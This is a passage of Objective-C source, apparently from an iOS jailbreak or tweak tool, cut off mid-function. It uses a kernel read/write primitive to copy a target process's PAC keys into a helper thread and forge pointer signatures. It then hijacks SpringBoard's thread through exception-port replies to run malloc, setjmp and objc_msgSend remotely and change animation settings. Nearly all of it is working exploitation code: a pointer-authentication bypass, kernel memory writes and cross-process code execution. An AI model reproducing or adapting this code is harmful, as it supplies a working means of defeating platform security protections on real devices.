    memcpy(&state, &signedState, sizeof(state));
    signer->signedValues[0] = 0;
    signer->signedValues[1] = 0;
    state.x[16] = first & kDuoUserVAMask;
    state.x[17] = firstModifier;
    state.x[20] = second & kDuoUserVAMask;
    state.x[21] = secondModifier;
    state.x[22] = (uint64_t)(uintptr_t)&signer->signedValues[0];
    kr = thread_set_state(signer->thread, ARM_THREAD_STATE64,
        (thread_state_t)&state, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"prepared PAC helper thread_set_state failed: 0x%x", kr]);
        return NO;
    }
    if (!RCWrite64(signer->kernelThread +
                       kKRWDuoRemoteCallOffsetsCurrent.thread_options,
                   signer->originalOptions, error,
                   @"PAC helper options restore")) {
        return NO;
    }
    signer->optionsMarked = NO;
    kr = thread_resume(signer->thread);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(37, @"PAC helper resume failed");
        return NO;
    }
    signer->resumed = YES;
    RCDuoExceptionMessage message = {0};
    if (!RCWaitException(signer->exceptionPort, &message, 3000, error,
                         @"PAC helper")) return NO;
    *signedFirst = signer->signedValues[0];
    *signedSecond = signer->signedValues[1];
    uint64_t strippedFirst = first & kDuoUserVAMask;
    uint64_t strippedSecond = second & kDuoUserVAMask;
    BOOL validReturnTrap = message.exception == EXC_BAD_ACCESS &&
        message.codeCount >= 2 && message.code[1] == UINT64_C(0x401);
    if (!validReturnTrap ||
        (*signedFirst & kDuoUserVAMask) != strippedFirst ||
        (*signedSecond & kDuoUserVAMask) != strippedSecond ||
        *signedFirst == strippedFirst || *signedSecond == strippedSecond) {
        if (error) *error = RCError(58, [NSString stringWithFormat:
            @"PAC helper signature mismatch: exception=%u code1=0x%016llx state_count=%u pc=0x%016llx lr=0x%016llx flags=0x%x mem16=0x%016llx mem20=0x%016llx state16=0x%016llx state20=0x%016llx expected16=0x%016llx expected20=0x%016llx",
            message.exception, message.codeCount >= 2 ? message.code[1] : 0,
            message.oldStateCount, message.state.pc, message.state.lr,
            message.state.flags, *signedFirst, *signedSecond,
            message.state.x[16], message.state.x[20],
            strippedFirst, strippedSecond]);
        return NO;
    }
    return YES;
}

static uint64_t RCBlendDiscriminator(uint32_t flags, uint64_t discriminator) {
    return ((uint64_t)flags & UINT64_C(0xff000000)) | discriminator;
}

static void *RCDuoCooperativePACThread(void *rawContext) {
    RCDuoCoopPACContext *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    for (;;) {
        while (atomic_load_explicit(&context->phase,
                                    memory_order_acquire) != 2)
            __asm__ volatile("yield");
        uint64_t first = atomic_load_explicit(&context->first,
                                               memory_order_relaxed);
        uint64_t firstModifier = atomic_load_explicit(
            &context->firstModifier, memory_order_relaxed);
        uint64_t second = atomic_load_explicit(&context->second,
                                                memory_order_relaxed);
        uint64_t secondModifier = atomic_load_explicit(
            &context->secondModifier, memory_order_relaxed);
        __asm__ volatile(
            "mov x16, %[first]\n"
            "mov x17, %[firstModifier]\n"
            ".long 0xdac10230\n"
            "mov %[first], x16\n"
            "mov x20, %[second]\n"
            "mov x21, %[secondModifier]\n"
            ".long 0xdac102b4\n"
            "mov %[second], x20\n"
            : [first] "+r"(first), [second] "+r"(second)
            : [firstModifier] "r"(firstModifier),
              [secondModifier] "r"(secondModifier)
            : "x16", "x17", "x20", "x21");
        atomic_store_explicit(&context->signedFirst, first,
                              memory_order_relaxed);
        atomic_store_explicit(&context->signedSecond, second,
                              memory_order_relaxed);
        if (context->computeJOPHashes) {
            context->originalJOPHash = RCComputeThreadStateJOPHash(
                &context->originalHashInputs);
            context->redirectedJOPHash = RCComputeThreadStateJOPHash(
                &context->redirectedHashInputs);
        }
        atomic_store_explicit(&context->phase, 3, memory_order_release);
        while (atomic_load_explicit(&context->phase,
                                    memory_order_acquire) == 3)
            __asm__ volatile("yield");
    }
}

static BOOL RCPrepareCooperativePACSigner(uint64_t selfTask,
                                          uint64_t ropKey, uint64_t jopKey,
                                          RCDuoPACSigner *signer,
                                          NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if ((ropKey | jopKey) == 0) {
        if (error) *error = RCError(56, @"target PAC keys were both zero");
        return NO;
    }
    signer->cooperative = calloc(1, sizeof(*signer->cooperative));
    if (!signer->cooperative) {
        if (error) *error = RCError(87,
            @"cooperative signer context allocation failed");
        return NO;
    }
    pthread_t pthread;
    int createResult = pthread_create(&pthread, NULL,
        RCDuoCooperativePACThread, signer->cooperative);
    if (createResult != 0) {
        if (error) *error = RCError(87,
            @"cooperative signer pthread_create failed");
        return NO;
    }
    pthread_detach(pthread);
    signer->cooperativeCreated = YES;
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&signer->cooperative->phase,
                                 memory_order_acquire) == 1) break;
        usleep(10000);
    }
    signer->thread = atomic_load_explicit(
        &signer->cooperative->threadPort, memory_order_acquire);
    if (!MACH_PORT_VALID(signer->thread)) {
        if (error) *error = RCError(87,
            @"cooperative signer thread did not publish its port");
        return NO;
    }
    if (!RCResolvePortKobject(selfTask, signer->thread,
                              &signer->kernelThread, error)) return NO;
    uint64_t originalRopKey = 0;
    uint64_t verifiedRopKey = 0, verifiedJopKey = 0;
    if (!RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &originalRopKey, error,
                  @"cooperative signer original ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_rop_pid, ropKey,
                   error, @"cooperative signer ROP key") ||
        !RCWrite64(signer->kernelThread + o->thread_jop_pid, jopKey,
                   error, @"cooperative signer JOP key") ||
        !RCRead64(signer->kernelThread + o->thread_rop_pid,
                  &verifiedRopKey, error,
                  @"cooperative signer ROP key readback") ||
        !RCRead64(signer->kernelThread + o->thread_jop_pid,
                  &verifiedJopKey, error,
                  @"cooperative signer JOP key readback") ||
        verifiedRopKey != ropKey || verifiedJopKey != jopKey) {
        if (error && !*error) *error = RCError(57,
            @"cooperative signer key readback mismatch");
        return NO;
    }
    /* The PAC keys are loaded on context switch, not by the field stores.
     * Force one stop/resume after the verified transplant so the helper cannot
     * accidentally sign with whichever hardware key happened to be live. */
    kern_return_t switchKR = thread_suspend(signer->thread);
    if (switchKR != KERN_SUCCESS) {
        if (error) *error = RCError(159, [NSString stringWithFormat:
            @"cooperative signer forced switch suspend failed: 0x%x",
            switchKR]);
        return NO;
    }
    switchKR = thread_resume(signer->thread);
    if (switchKR != KERN_SUCCESS) {
        if (error) *error = RCError(159, [NSString stringWithFormat:
            @"cooperative signer forced switch resume failed: 0x%x",
            switchKR]);
        return NO;
    }
    signer->expectDifferent = originalRopKey != ropKey;
    return YES;
}

static BOOL RCExecuteCooperativePACSigner(RCDuoPACSigner *signer,
                                           uint64_t first,
                                           uint64_t firstModifier,
                                           uint64_t second,
                                           uint64_t secondModifier,
                                           uint64_t *signedFirst,
                                           uint64_t *signedSecond,
                                           NSError **error) {
    return RCExecuteCooperativePACSignerWithJOPHashes(
        signer, first, firstModifier, second, secondModifier,
        NULL, NULL, signedFirst, signedSecond, NULL, NULL, error);
}

static BOOL RCExecuteCooperativePACSignerWithJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error) {
    RCDuoCoopPACContext *context = signer->cooperative;
    if (!context || !MACH_PORT_VALID(signer->thread) ||
        atomic_load_explicit(&context->phase, memory_order_acquire) != 1) {
        if (error) *error = RCError(34,
            @"cooperative PAC signer was not prepared");
        return NO;
    }
    BOOL computeJOPHashes = originalHashInputs && redirectedHashInputs &&
        originalJOPHash && redirectedJOPHash;
    if ((originalHashInputs || redirectedHashInputs || originalJOPHash ||
         redirectedJOPHash) && !computeJOPHashes) {
        if (error) *error = RCError(106,
            @"incomplete cooperative JOP hash request");
        return NO;
    }
    atomic_store_explicit(&context->first, first & kDuoUserVAMask,
                          memory_order_relaxed);
    atomic_store_explicit(&context->firstModifier, firstModifier,
                          memory_order_relaxed);
    atomic_store_explicit(&context->second, second & kDuoUserVAMask,
                          memory_order_relaxed);
    atomic_store_explicit(&context->secondModifier, secondModifier,
                          memory_order_relaxed);
    context->computeJOPHashes = computeJOPHashes;
    if (computeJOPHashes) {
        context->originalHashInputs = *originalHashInputs;
        context->redirectedHashInputs = *redirectedHashInputs;
        context->originalJOPHash = 0;
        context->redirectedJOPHash = 0;
    }
    atomic_store_explicit(&context->phase, 2, memory_order_release);
    for (unsigned tick = 0; tick < 1000; ++tick) {
        if (atomic_load_explicit(&context->phase,
                                 memory_order_acquire) == 3) break;
        usleep(10000);
    }
    if (atomic_load_explicit(&context->phase,
                             memory_order_acquire) != 3) {
        if (error) *error = RCError(58,
            @"cooperative PAC signer did not complete in ten seconds");
        return NO;
    }
    *signedFirst = atomic_load_explicit(&context->signedFirst,
                                        memory_order_acquire);
    *signedSecond = atomic_load_explicit(&context->signedSecond,
                                         memory_order_acquire);
    if (computeJOPHashes) {
        *originalJOPHash = context->originalJOPHash;
        *redirectedJOPHash = context->redirectedJOPHash;
    }
    uint64_t strippedFirst = first & kDuoUserVAMask;
    uint64_t strippedSecond = second & kDuoUserVAMask;
    uint64_t localSecond = RCLocalPACIA(strippedSecond, secondModifier);
    if ((*signedFirst & kDuoUserVAMask) != strippedFirst ||
        (*signedSecond & kDuoUserVAMask) != strippedSecond ||
        *signedFirst == strippedFirst || *signedSecond == strippedSecond ||
        (signer->expectDifferent && *signedSecond == localSecond)) {
        if (error) *error = RCError(58, [NSString stringWithFormat:
            @"cooperative PAC signature mismatch: first=0x%016llx second=0x%016llx local_second=0x%016llx target_key_diff=%d",
            *signedFirst, *signedSecond, localSecond,
            signer->expectDifferent]);
        return NO;
    }
    if (computeJOPHashes && (!*originalJOPHash || !*redirectedJOPHash)) {
        if (error) *error = RCError(107,
            @"cooperative JOP hash oracle returned zero");
        return NO;
    }
    atomic_store_explicit(&context->phase, 1, memory_order_release);
    return YES;
}

typedef struct {
    BOOL enabled;
    double openSpeed;
    double closeSpeed;
    BOOL syncHome;
    BOOL doubleTapLock;
    BOOL statusBarSeconds;
} RCDuoAnimSpeedOptions;

static double RCDuoClampAnimSpeed(double value) {
    if (value != value || value <= 0.0) return 1.0;
    if (value < 0.15) return 0.15;
    if (value > 3.0) return 3.0;
    return value;
}

static BOOL RCDuoTranslateSharedCacheAddress(
    RCDuoPACSigner *signer, uint64_t localAddress,
    BOOL requireImageSlide, uint64_t *targetAddress,
    NSError **error, NSString *label) {
    uint64_t canonical = localAddress & kDuoUserVAMask;
    uint32_t localSlide = signer->localSharedCacheSlide;
    uint32_t targetSlide = signer->targetSharedCacheSlide;
    if (!canonical || localSlide == UINT32_MAX ||
        targetSlide == UINT32_MAX ||
        (localSlide & 0x3fff) != 0 || (targetSlide & 0x3fff) != 0 ||
        canonical < localSlide) {
        if (error) *error = RCError(164, [NSString stringWithFormat:
            @"invalid shared-cache mapping for %@", label]);
        return NO;
    }
    if (requireImageSlide) {
        intptr_t imageSlide = 0;
        if (!RCDyldSlideForAddress(
                (const void *)(uintptr_t)canonical, &imageSlide) ||
            imageSlide < 0 || (uint64_t)imageSlide > UINT32_MAX ||
            (uint32_t)imageSlide != localSlide) {
            if (error) *error = RCError(164, [NSString stringWithFormat:
                @"%@ was not in the expected local shared cache", label]);
            return NO;
        }
    }
    uint64_t translated = canonical - localSlide + targetSlide;
    if (!translated || translated > kDuoUserVAMask) {
        if (error) *error = RCError(164, [NSString stringWithFormat:
            @"translated shared-cache address was invalid for %@", label]);
        return NO;
    }
    *targetAddress = translated;
    return YES;
}

static BOOL RCDuoRemoteDispatch(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t function, const uint64_t *arguments, NSUInteger argumentCount,
    const uint64_t *calleeSavedData, NSUInteger calleeSavedCount,
    uint64_t *result, krw_log_block_t logger, NSError **error,
    NSString *label) {
    if (!*pendingActive || !function || argumentCount > 8 ||
        calleeSavedCount > 10) {
        if (error) *error = RCError(160,
            [NSString stringWithFormat:@"invalid remote dispatch %@", label]);
        return NO;
    }

    uint64_t targetFunction = 0;
    if (!RCDuoTranslateSharedCacheAddress(
            signer, function, YES, &targetFunction, error, label)) {
        return NO;
    }
    RCDuoThreadState state = pending->state;
    uint64_t signedPC = 0, signedLR = 0;
    BOOL noPtrauth =
        (state.flags & RCArmThreadState64NoPtrauth) != 0;
    if (noPtrauth) {
        /* The exact x1 kernel's machine-thread flag makes the state converter
         * copy these canonical values without cross-task PAC authentication.
         * The callee's own PACIBSP/RETAB pair signs and authenticates the raw
         * 0x401 LR normally. */
        signedPC = targetFunction;
        signedLR = UINT64_C(0x401);
    } else {
        uint64_t pcModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x7481000000000000));
        uint64_t lrModifier = RCBlendDiscriminator(
            state.flags, UINT64_C(0x77d3000000000000));
        if (!RCExecutePACSigner(signer, targetFunction, pcModifier,
                UINT64_C(0x401), lrModifier, &signedPC, &signedLR, error)) {
            return NO;
        }
    }
    state.flags &= ~(RCArmThreadState64IBSignedLR |
                     RCArmThreadState64KernelSignedPC |
                     RCArmThreadState64KernelSignedLR);
    state.pc = signedPC;
    state.lr = signedLR;
    memset(state.x, 0, 8 * sizeof(state.x[0]));
    for (NSUInteger index = 0; index < argumentCount; ++index)
        state.x[index] = arguments[index];
    for (NSUInteger index = 0; index < calleeSavedCount; ++index)
        state.x[19 + index] = calleeSavedData[index];

    if (!RCPrepareCrossProcessExceptionReply(
            targetThread, targetOriginalOptions, label, logger, error) ||
        !RCReplyException(pending, &state, error, label)) {
        return NO;
    }
    *pendingActive = NO;

    RCDuoExceptionMessage next = {0};
    if (!RCWaitException(exceptionPort, &next, MACH_MSG_TIMEOUT_NONE,
                         error, label)) return NO;
    *pending = next;
    *pendingActive = YES;
    BOOL valid = next.exception == EXC_BAD_ACCESS && next.codeCount >= 2 &&
        next.code[1] == UINT64_C(0x401);
    RCLog(logger,
        @"RC DUO CALL call=%@ mode=%@ function=0x%016llx return=0x%016llx exception=%u code1=0x%016llx valid=%d",
        label, noPtrauth ? @"no-ptrauth" : @"signed",
        targetFunction, next.state.x[0], next.exception,
        next.codeCount >= 2 ? next.code[1] : 0, valid);
    if (!valid) {
        RCLog(logger,
            @"RC DUO INVALID_DETAIL call=%@ pc=0x%016llx lr=0x%016llx sp=0x%016llx x1=0x%016llx x2=0x%016llx x16=0x%016llx x17=0x%016llx flags=0x%x",
            label, next.state.pc, next.state.lr, next.state.sp,
            next.state.x[1], next.state.x[2], next.state.x[16],
            next.state.x[17], next.state.flags);
        if (error) *error = RCError(161, [NSString stringWithFormat:
            @"remote call %@ did not reach the return sentinel", label]);
        return NO;
    }
    if (result) *result = next.state.x[0];
    return YES;
}

static uint64_t RCDuoClass(RCDuoPACSigner *signer, const char *name) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        dlopen("/System/Library/Frameworks/Foundation.framework/Foundation",
               RTLD_NOW);
        dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
        dlopen("/System/Library/Frameworks/QuartzCore.framework/QuartzCore",
               RTLD_NOW);
    });
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(
        signer, (uint64_t)(uintptr_t)objc_getClass(name), NO,
        &target, NULL, [NSString stringWithFormat:@"class:%s", name]);
    return target;
}

static uint64_t RCDuoSelector(RCDuoPACSigner *signer, const char *name) {
    uint64_t target = 0;
    (void)RCDuoTranslateSharedCacheAddress(
        signer, (uint64_t)(uintptr_t)sel_registerName(name), NO,
        &target, NULL, [NSString stringWithFormat:@"selector:%s", name]);
    return target;
}

static BOOL RCDuoRemoteMessage(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t objcMsgSend, uint64_t receiver, const char *selector,
    NSUInteger argumentCount, uint64_t a1, uint64_t a2, uint64_t a3,
    uint64_t a4, uint64_t *result, krw_log_block_t logger,
    NSError **error) {
    uint64_t arguments[6] = {
        receiver, RCDuoSelector(signer, selector), a1, a2, a3, a4,
    };
    if (!arguments[1]) {
        if (error) *error = RCError(165, [NSString stringWithFormat:
            @"selector translation failed for %s", selector]);
        return NO;
    }
    return RCDuoRemoteDispatch(
        signer, targetThread, targetOriginalOptions, exceptionPort,
        pending, pendingActive, objcMsgSend, arguments, 2 + argumentCount,
        NULL, 0, result, logger, error,
        [NSString stringWithFormat:@"objc:%s", selector]);
}

static BOOL RCDuoWriteTargetBytes(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t setjmpFn, uint64_t targetAddress,
    const void *bytes, size_t size, krw_log_block_t logger,
    NSError **error, NSString *label) {
    const size_t spillBytes = 80;
    const uint8_t *source = bytes;
    size_t spills = (size + spillBytes - 1) / spillBytes;
    for (size_t index = 0; index < spills; ++index) {
        uint64_t data[10] = {0};
        size_t amount = size - index * spillBytes;
        if (amount > spillBytes) amount = spillBytes;
        memcpy(data, source + index * spillBytes, amount);
        uint64_t arguments[1] = {targetAddress + index * spillBytes};
        if (!RCDuoRemoteDispatch(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, setjmpFn, arguments, 1, data, 10,
                NULL, logger, error,
                [label stringByAppendingFormat:@"-%zu", index])) {
            return NO;
        }
    }
    return YES;
}

static BOOL RCDuoRemotePhasePause(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    uint64_t seconds, uint64_t difftimeFn, uint64_t runLoopFn,
    uint64_t runLoopMode, krw_log_block_t logger, NSError **error,
    NSString *phase) {
    // The animation-speed walk performs dozens of exception round trips in
    // a row while SpringBoard's main thread is parked on our exception port.
    // Service its main run loop periodically so watchdogd sees a responsive
    // SpringBoard instead of killing it partway through the update.
    //
    // difftime seeds d0 with the run-loop timeout without needing an
    // ARM_NEON_STATE64 reply; RCDuoRemoteDispatch then only has to populate
    // the integer argument registers for CFRunLoopRunInMode.
    uint64_t arguments[2] = {seconds, 0};
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, difftimeFn, arguments, 2, NULL, 0,
            NULL, logger, error,
            [phase stringByAppendingString:@"-duration"])) {
        return NO;
    }
    arguments[0] = runLoopMode;
    arguments[1] = 0; /* returnAfterSourceHandled = false */
    uint64_t reason = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, runLoopFn, arguments, 2, NULL, 0,
            &reason, logger, error,
            [phase stringByAppendingString:@"-run-loop"])) {
        return NO;
    }
    RCLog(logger,
        @"RC DUO CALL phase=%@ resumed=1 method=remote-run-loop seconds=%u reason=%llu",
        phase, (unsigned)seconds, reason);
    return YES;
}

static BOOL RCDuoApplyAnimationSpeed(
    RCDuoPACSigner *signer, uint64_t targetThread,
    uint64_t targetOriginalOptions, mach_port_t exceptionPort,
    RCDuoExceptionMessage *pending, BOOL *pendingActive,
    const RCDuoAnimSpeedOptions *options, void (^progress)(NSInteger),
    krw_log_block_t logger, NSError **error) {
    static const char *const kOpenKeys[] = {
        "homeGestureCenterRowZoomUpSettings",
        "homeGestureEdgeRowZoomUpSettings",
        "zoomUpSettings",
        "genieFullScreenCenterRowZoomUpSettings",
        "genieFullScreenEdgeRowZoomUpSettings",
        "genieWindowedZoomUpSettings",
        "centerZoomSettings",
        "launchAppFromSwitcherSettings",
        "iconFadeInSettings",
    };
    static const char *const kCloseKeys[] = {
        "homeGestureBottomRowZoomDownLayoutSettings",
        "homeGestureBottomRowZoomDownPositionSettings",
        "homeGestureBottomRowZoomDownScaleSettings",
        "homeGestureTopRowZoomDownLayoutSettings",
        "homeGestureTopRowZoomDownPositionSettings",
        "homeGestureTopRowZoomDownScaleSettings",
        "homeGestureSmallWidgetZoomDownLayoutSettings",
        "homeGestureSmallWidgetZoomDownPositionSettings",
        "homeGestureSmallWidgetZoomDownScaleSettings",
        "homeGestureMediumWidgetZoomDownLayoutSettings",
        "homeGestureMediumWidgetZoomDownPositionSettings",
        "homeGestureMediumWidgetZoomDownScaleSettings",
        "homeGestureLargeWidgetZoomDownLayoutSettings",
        "homeGestureLargeWidgetZoomDownPositionSettings",
        "homeGestureLargeWidgetZoomDownScaleSettings",
        "iconZoomDownSettings",
        "switcherToHomeSettings",
        "switcherZoomDownIconFadeOutSettings",
    };
    static const char *const kHomeSyncKeys[] = {
        "homeScreenScaleSettings",
        "homeScreenOpacitySettings",
        "wallpaperScaleSettings",
        "floatingDockIconFadeSettings",
    };
    if (!options) return NO;
    if (!options->enabled) {
        RCLog(logger, @"RC DUO ANIM_SPEED SKIP enabled=0");
        return YES;
    }

    double openSpeed = RCDuoClampAnimSpeed(options->openSpeed);
    double closeSpeed = RCDuoClampAnimSpeed(options->closeSpeed);
    double homeSpeed = (openSpeed + closeSpeed) * 0.5;
    BOOL syncHome = options->syncHome;

    uint64_t objcMsgSend = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "_setjmp");
    uint64_t objcGetClassFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "objc_getClass");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                       "difftime");
    uint64_t runLoopFn = (uint64_t)(uintptr_t)dlsym(
        RTLD_DEFAULT, "CFRunLoopRunInMode");
    void *runLoopModeSymbol = dlsym(RTLD_DEFAULT,
                                    "kCFRunLoopDefaultMode");
    uint64_t runLoopMode = runLoopModeSymbol ?
        *(uint64_t *)runLoopModeSymbol : 0;
    if (!objcMsgSend || !mallocFn || !setjmpFn || !objcGetClassFn ||
        !difftimeFn || !runLoopFn || !runLoopMode) {
        if (error) *error = RCError(171,
            @"animation speed remote call targets were unavailable");
        return NO;
    }
    if (!RCDuoTranslateSharedCacheAddress(
            signer, runLoopMode, NO, &runLoopMode, error,
            @"kCFRunLoopDefaultMode")) return NO;

    uint64_t stringClass = RCDuoClass(signer, "NSString");
    uint64_t decimalClass = RCDuoClass(signer, "NSDecimalNumber");
    if (!stringClass || !decimalClass) {
        if (error) *error = RCError(172,
            @"animation speed Foundation classes were unavailable");
        return NO;
    }

    char blob[0x2000] = {0};
    size_t blobLen = 0;
    size_t offClassName = 0, offAnimSettingsKey = 0;
    size_t offOpenSpeed = 0, offCloseSpeed = 0, offHomeSpeed = 0;
    size_t offOpenKeys[sizeof(kOpenKeys) / sizeof(kOpenKeys[0])] = {0};
    size_t offCloseKeys[sizeof(kCloseKeys) / sizeof(kCloseKeys[0])] = {0};
    size_t offHomeKeys[sizeof(kHomeSyncKeys) / sizeof(kHomeSyncKeys[0])] = {0};
#define RC_ANIM_APPEND(target, offsetVar, value) do { \
    size_t _len = strlen(value) + 1; \
    if (blobLen + _len > sizeof(blob)) { \
        if (error) *error = RCError(173, @"animation speed string table overflow"); \
        return NO; \
    } \
    (offsetVar) = blobLen; \
    memcpy(blob + blobLen, (value), _len); \
    blobLen += _len; \
} while (0)
    RC_ANIM_APPEND(blob, offClassName, "SBAppSwitcherDomain");
    RC_ANIM_APPEND(blob, offAnimSettingsKey, "animationSettings");
    char keyPath[160] = {0};
    for (size_t index = 0; index < sizeof(kOpenKeys) / sizeof(kOpenKeys[0]);
         ++index) {
        snprintf(keyPath, sizeof(keyPath), "%s.response", kOpenKeys[index]);
        RC_ANIM_APPEND(blob, offOpenKeys[index], keyPath);
    }
    for (size_t index = 0; index < sizeof(kCloseKeys) / sizeof(kCloseKeys[0]);
         ++index) {
        snprintf(keyPath, sizeof(keyPath), "%s.response", kCloseKeys[index]);
        RC_ANIM_APPEND(blob, offCloseKeys[index], keyPath);
    }
    for (size_t index = 0;
         index < sizeof(kHomeSyncKeys) / sizeof(kHomeSyncKeys[0]); ++index) {
        snprintf(keyPath, sizeof(keyPath), "%s.response",
                 kHomeSyncKeys[index]);
        RC_ANIM_APPEND(blob, offHomeKeys[index], keyPath);
    }
    char speedText[64] = {0};
    snprintf(speedText, sizeof(speedText), "%.17g", openSpeed);
    RC_ANIM_APPEND(blob, offOpenSpeed, speedText);
    snprintf(speedText, sizeof(speedText), "%.17g", closeSpeed);
    RC_ANIM_APPEND(blob, offCloseSpeed, speedText);
    snprintf(speedText, sizeof(speedText), "%.17g", homeSpeed);
    RC_ANIM_APPEND(blob, offHomeSpeed, speedText);
#undef RC_ANIM_APPEND

    uint64_t arguments[8] = {0};
    uint64_t result = 0;
    arguments[0] = 0x2000;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, mallocFn, arguments, 1, NULL, 0,
            &result, logger, error, @"anim-malloc")) return NO;
    uint64_t buffer = result;
    if (!buffer) {
        if (error) *error = RCError(174,
            @"animation speed target buffer allocation failed");
        return NO;
    }
    if (!RCDuoWriteTargetBytes(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, setjmpFn, buffer, blob, blobLen, logger,
            error, @"anim-spill")) return NO;
    if (progress) progress(1);

    uint64_t classArguments[1] = {buffer + offClassName};
    uint64_t domainClass = 0;
    if (!RCDuoRemoteDispatch(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcGetClassFn, classArguments, 1,
            NULL, 0, &domainClass, logger, error, @"anim-class")) return NO;
    if (!domainClass) {
        if (error) *error = RCError(175,
            @"SBAppSwitcherDomain was unavailable in SpringBoard");
        return NO;
    }

    uint64_t animSettingsKey = 0;
    if (!RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, stringClass,
            "stringWithUTF8String:", 1, buffer + offAnimSettingsKey,
            0, 0, 0, &animSettingsKey, logger, error) ||
        !animSettingsKey) {
        if (error && !*error) *error = RCError(176,
            @"animationSettings key string creation failed");
        return NO;
    }
    uint64_t rootSettings = 0;
    if (!RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, domainClass,
            "rootSettings", 0, 0, 0, 0, 0, &rootSettings, logger, error) ||
        !rootSettings) {
        if (error && !*error) *error = RCError(177,
            @"SBAppSwitcherDomain rootSettings was nil");
        return NO;
    }
    uint64_t animSettings = 0;
    if (!RCDuoRemoteMessage(
            signer, targetThread, targetOriginalOptions, exceptionPort,
            pending, pendingActive, objcMsgSend, rootSettings,
            "valueForKey:", 1, animSettingsKey, 0, 0, 0, &animSettings,
            logger, error) ||
        !animSettings) {
        if (error && !*error) *error = RCError(178,
            @"SpringBoard animationSettings was nil");
        return NO;
    }

    uint64_t speedDecimals[3] = {0};
    size_t speedOffsets[3] = {offOpenSpeed, offCloseSpeed, offHomeSpeed};
    for (unsigned index = 0; index < 3; ++index) {
        uint64_t speedString = 0;
        if (!RCDuoRemoteMessage(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, stringClass,
                "stringWithUTF8String:", 1, buffer + speedOffsets[index],
                0, 0, 0, &speedString, logger, error) ||
            !speedString ||
            !RCDuoRemoteMessage(
                signer, targetThread, targetOriginalOptions, exceptionPort,
                pending, pendingActive, objcMsgSend, decimalClass,
                "decimalNumberWithString:", 1, speedString, 0, 0, 0,
                &speedDecimals[index], logger, error) ||
            !speedDecimals[index]) {
            if (error && !*error) *error = RCError(179,
                @"animation speed decimal creation failed");
            return NO;
        }
    }

    unsigned applied = 0, skipped = 0, processedKeys = 0;
#define RC_ANIM_CHECKIN() do { \
        ++processedKeys; \
        if ((processedKeys % 4) == 0) { \
            if (!RCDuoRemotePhasePause( \
                    signer, targetThread, targetOriginalOptions, \
                    exceptionPort, pending, pendingActive, 1, difftimeFn, \
                    runLoopFn, runLoopMode, logger, error, \
                    [NSString stringWithFormat:@"anim-checkin-%u", \
                        processedKeys])) return NO; \
        } \
    } while (0)
    for (unsigned group = 0; group < 3; ++group) {
        const char *const *keys = group == 0 ? kOpenKeys :
            group == 1 ? kCloseKeys : kHomeSyncKeys;
        const size_t *offsets = group == 0 ? offOpenKeys :
            group == 1 ? offCloseKeys : offHomeKeys;
        size_t count = group == 0 ?
            sizeof(kOpenKeys) / sizeof(kOpenKeys[0]) :
            group == 1 ? sizeof(kCloseKeys) / sizeof(kCloseKeys[0]) :
            sizeof(kHomeSyncKeys) / sizeof(kHomeSyncKeys[0]);
        if (group == 2 && !syncHome) {
            skipped += (unsigned)count;
            continue;
        }
        uint64_t speedDecimal = speedDecimals[group];
        for (size_t index = 0; index < count; ++index) {
            uint64_t keyObject = 0;
            if (!RCDuoRemoteMessage(
                    signer, targetThread, targetOriginalOptions,
                    exceptionPort, pending, pendingActive, objcMsgSend,
                    stringClass, "stringWithUTF8String:", 1,
